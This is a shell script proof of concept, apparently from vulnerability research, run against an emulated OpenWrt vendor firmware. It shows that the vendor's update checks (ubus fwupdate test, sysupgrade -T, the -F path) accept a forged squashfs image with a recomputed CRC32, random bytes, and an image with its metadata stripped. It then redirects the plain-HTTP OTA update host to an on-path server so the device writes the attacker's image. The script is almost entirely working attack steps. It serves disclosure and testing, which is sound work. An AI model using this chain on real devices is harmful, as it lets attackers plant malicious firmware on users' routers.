echo "=== B03-16 emulation PoC: vendor userland $(cat /etc/openwrt_release | tr -d '\n') ==="
echo "--- fwupdate ubus object"; ubus -v list fwupdate | tr -d '\n\t' | tr -s ' '; echo
echo "--- md5 of vendor update-chain files"; md5sum /sbin/fwupdated /sbin/sysupgrade /usr/bin/fwtool /lib/upgrade/platform.sh /lib/upgrade/fwtool.sh
echo "--- LAB STEP: QEMU virt has no NAND. Load the Debian MTD core and bind a static partition table over /proc/mtd (read by fwupdated for its size check)"
curl -s -o /tmp/mtd.ko http://192.168.1.2:8000/mtd.ko; insmod /tmp/mtd.ko; echo "insmod mtd.ko rc=$?"
cat > /tmp/mtd.txt <<'EOT'
dev:    size   erasesize  name
mtd0: 00100000 00020000 "BL2"
mtd1: 00040000 00020000 "u-boot-env"
mtd2: 00100000 00020000 "factory"
mtd3: 08000000 00020000 "fwdi"
mtd4: 06000000 00020000 "ubi"
EOT
mount --bind /tmp/mtd.txt /proc/mtd; echo "mount --bind /tmp/mtd.txt /proc/mtd rc=$?"
for f in orig tampered garbage nometa; do curl -s -o /tmp/$f.bin http://192.168.1.2:8000/$f.bin; done; md5sum /tmp/orig.bin /tmp/tampered.bin /tmp/garbage.bin /tmp/nometa.bin
echo "--- [A] ORIGINAL vendor image: ubus call fwupdate test"
ubus call fwupdate test '{"file":"/tmp/orig.bin"}' | tr -d '\n\t' | tr -s ' '; echo
echo "--- [B] FORGED image (attacker squashfs + attacker-recomputed CRC32, vendor metadata block unchanged)"
ubus call fwupdate test '{"file":"/tmp/tampered.bin"}' | tr -d '\n\t' | tr -s ' '; echo
echo "--- [B] sysupgrade -T /tmp/tampered.bin   (the pre-check the web UI runs before flashing, system_firmware.lua:30)"
sysupgrade -T /tmp/tampered.bin; echo "sysupgrade -T exit=$?"
echo "--- [C] 65536 random bytes"
ubus call fwupdate test '{"file":"/tmp/garbage.bin"}' | tr -d '\n\t' | tr -s ' '; echo
sysupgrade -T /tmp/garbage.bin; echo "sysupgrade -T exit=$?"
echo "--- [C] same file with -F (what fwupdated's OTA path passes)"
sysupgrade -F -T /tmp/garbage.bin; echo "sysupgrade -F -T exit=$?"
echo "--- [D] vendor image with the fwtool metadata block stripped"
sysupgrade -T /tmp/nometa.bin; echo "sysupgrade -T exit=$?"
echo "--- [E] OTA check: default URL is http://update.snr.systems/update.xml (uci override unset); /etc/hosts pins the name to the on-path lab server"
uci -q get system.@system[0].fwupdate_xml_url; echo "uci fwupdate_xml_url rc=$? (non-zero = unset)"
grep -a -o 'http://update.snr.systems/update.xml' /sbin/fwupdated | head -1
grep update.snr.systems /etc/hosts
ubus call fwupdate check | tr -d '\n\t' | tr -s ' '; echo
echo "--- [H] OTA UPDATE: ubus call fwupdate update (payload fetched over plain HTTP from the on-path server)"
( i=0; s=""; while [ $i -lt 300 ]; do
    st=$(ubus call fwupdate state 2>/dev/null | tr -d '\n\t '); [ "$st" != "$s" ] && echo "[t=$i] fwupdate.state $st" && s="$st"
    ps w | grep -v grep | grep 'sbin/sysupgrade' | sed "s/^/[t=$i] process: /"
    usleep 200000; i=$((i+1)); done ) &
sleep 1
ubus -t 400 call fwupdate update '{}' | tr -d '\n\t' | tr -s ' '; echo " (update reply)"
echo "--- OTA payload written by fwupdated:"; ls -l /tmp/fwupdate.bin; md5sum /tmp/fwupdate.bin
echo "--- attacker image (tampered.bin) md5 for comparison:"; md5sum /tmp/tampered.bin
wait
